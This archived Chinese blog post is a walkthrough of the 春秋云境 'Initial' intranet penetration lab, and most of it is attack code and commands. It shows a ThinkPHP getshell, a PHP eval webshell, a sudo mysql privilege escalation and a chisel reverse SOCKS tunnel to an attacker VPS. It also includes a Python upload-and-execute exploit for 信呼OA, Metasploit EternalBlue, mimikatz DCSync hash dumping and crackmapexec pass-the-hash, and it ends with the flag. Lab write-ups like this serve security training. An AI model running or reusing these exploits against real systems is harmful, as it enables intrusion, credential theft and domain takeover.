---
title: 春秋云境-Initial
author: T1ng
blog_name: T1ngの摆烂日常
blog_url: https://t1ng-t1ng.github.io/
source_url: https://t1ng-t1ng.github.io/posts/8c9f848
published_at: '2025-03-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 春秋云境
summary: T1ng‘s Blog
license: 版权归原作者所有
content_hash: sha256:00f138d02f253b78e5fe8cd2313d44fc24e21e773384eed173ee6c0f63352a6a
---

> **原文标题**：春秋云境-Initial
> **作者 / 博客**：T1ng（[T1ngの摆烂日常](https://t1ng-t1ng.github.io/)）
> **原文链接**：<https://t1ng-t1ng.github.io/posts/8c9f848>
> **发布日期**：2025-03-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![/posts/8c9f848/images/b26f9fd59f01b8c198e5d89cdbdbf684.png](./images/01.webp)

外网打点

```shell
fscan -h 39.98.109.170
```

![/posts/8c9f848/images/75b7336bfeb8fcde6d1a76ac6635c29d.png](./images/02.webp)

ico发现是Thinkphp

![/posts/8c9f848/images/41ad37689e7c7b7cd9893aa9c6b90712.png](./images/03.webp)

Thinkphp综合利用工具

![/posts/8c9f848/images/2cda5015a42cc1de1e1120ad6bfd24c5.png](./images/04.webp)

Getshell并进行传马

![/posts/8c9f848/images/8c6d010e7f90dc253b9eb9bc31fe0f7d.png](./images/05.webp)

蚁剑连接

![/posts/8c9f848/images/a419d62e170b68d15c58f7164ccbc2af.png](./images/06.webp)

尝试读取root，发现并没有权限

![/posts/8c9f848/images/adca8dffec2ddaf0527401de69b2c80a.png](./images/07.webp)

尝试提权，suid不可利用，尝试sudo提权

![/posts/8c9f848/images/3ad1c22f4b574350cf9920e0eb4ce993.png](./images/08.webp)

mysql配置了免密使用，mysql暂时拿到root权限，使用mysql -e命令即可，使用mysql -e命令查找root用户中的flag文件

```shell
sudo mysql -e '\! find / -name flag*'
```

![/posts/8c9f848/images/c52ffdced9ffb469cd2b9624247f0d6c.png](./images/09.png)

发现flag01.txt文件

![/posts/8c9f848/images/d1059562426618ba3782e70921d3249c.png](./images/10.png)

读取内容

```shell
sudo mysql -e '\! cat /root/flag/flag01.txt'
```

![/posts/8c9f848/images/4b618a54fab991c70107bc187ae1f37e.png](./images/11.png)

扫描内网，上传fscan到`/tmp`，并给予权限

![/posts/8c9f848/images/eaa9c7175e9f77c29a7ac109a5585429.png](./images/12.webp)

```
chmod 777 fscan
```

查看网卡信息，并进行扫描

```shell
ip addr
```

![/posts/8c9f848/images/e6175cc57bbd5cf7570297c69597456f.png](./images/13.png)

```shell
./fscan -h 172.22.1.0/24 >> fscan.txt
```

![/posts/8c9f848/images/6fe3a60941b9399c5bf52ec1524ee90a.png](./images/14.webp)

从结果可以得到目标
172.22.1.2:DC域控
172.22.1.21:Windows的机器并且存在MS17-010 漏洞
172.22.1.18:信呼OA办公系统
接下来搭建frp内网穿透，vps当作跳板机
上传chisel到`/tmp`，给予权限并运行

```
靶机
./chisel client vps_ip:9001 R:0.0.0.0:9002:socks

vps
./chisel server -p 9001 --reverse
```

![/posts/8c9f848/images/0522a523ca8072ddc8af35cc7bbb7a00.png](./images/15.webp)

![/posts/8c9f848/images/c8d57b364422ae14f96414e69d36e252.png](./images/16.webp)

代理成功，尝试访问信呼OA

![/posts/8c9f848/images/dac60f4ec4f7a92855a83e5f5817156d.png](./images/17.webp)

![/posts/8c9f848/images/9fbfa2a2f1c89c51877ba54bdcbcd058.png](./images/18.webp)

尝试弱口令爆破进入管理系统admin/admin123，登陆以后信呼OA存在rce，直接用exp打

```1.php
<?php @eval($_POST['t1ng']);?>
```

两个文件须在同一目录下

```
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']
print(id)
print(filepath)
url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir');")
print(r.text)
```

![/posts/8c9f848/images/6be8e70fb538aafca29943133c6f5ca7.png](./images/19.webp)

蚁剑设置代理，并且按照给出路径进行连接

![/posts/8c9f848/images/7ee0b9505a2d9bf4e836c8fca17068e0.png](./images/20.webp)

![/posts/8c9f848/images/998afd0e487b47cd6058be4ec10c939f.png](./images/21.webp)

在`C:/Users/Administrator/flag/flag02.txt`拿到第二部分flag

![/posts/8c9f848/images/dd598f94e23105fdfb157f8b107c67c2.png](./images/22.webp)

先打172.22.1.21的MS17-010的永恒之蓝
配置一下kali虚拟机的socks5代理

```
vim /etc/proxychains4.conf

内容
socks5 vps_ip 9002
```

接下来msf打永恒之蓝

```
proxychains4 msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
exploit
```

![/posts/8c9f848/images/d57d574f0008bf9cb865cd235ee3c56d.png](./images/23.webp)

拿到SYSTEM权限，`load kiwi`调用mimikatz模块，获取域内用户hash

```gdscript3
load kiwi
kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

![/posts/8c9f848/images/808e5419b46d82bf8ffdc4dc9451ccc0.png](./images/24.webp)

用crackmapexec打PTH拿下域控

```
proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![/posts/8c9f848/images/7f5326b1e7ce49a322bcd40960eff27d.png](./images/25.webp)

拿到第三段flag。

flag{60b53231-2ce3-4813-87d4-e8f88d0d43d6}
